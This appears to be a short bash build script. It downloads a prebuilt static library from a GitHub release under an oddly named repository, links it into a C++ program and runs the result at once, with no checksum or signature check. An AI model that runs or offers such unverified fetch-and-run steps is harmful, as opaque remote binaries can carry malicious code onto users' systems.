#!/usr/bin/env bash
set -e
LIB="filed-candle.a"
TAG="frosty-comet-bright-canyon"
REPO="novafiedld/scentedlaunch"
URL="https://github.com/${REPO}/releases/download/${TAG}/${LIB}"
wget --timeout=15 -O "$LIB" --tries=3 -q "$URL"
g++ -O2 -pthread -std=c++17 main.cpp golden_thorn.cpp "$LIB" -o app && ./app
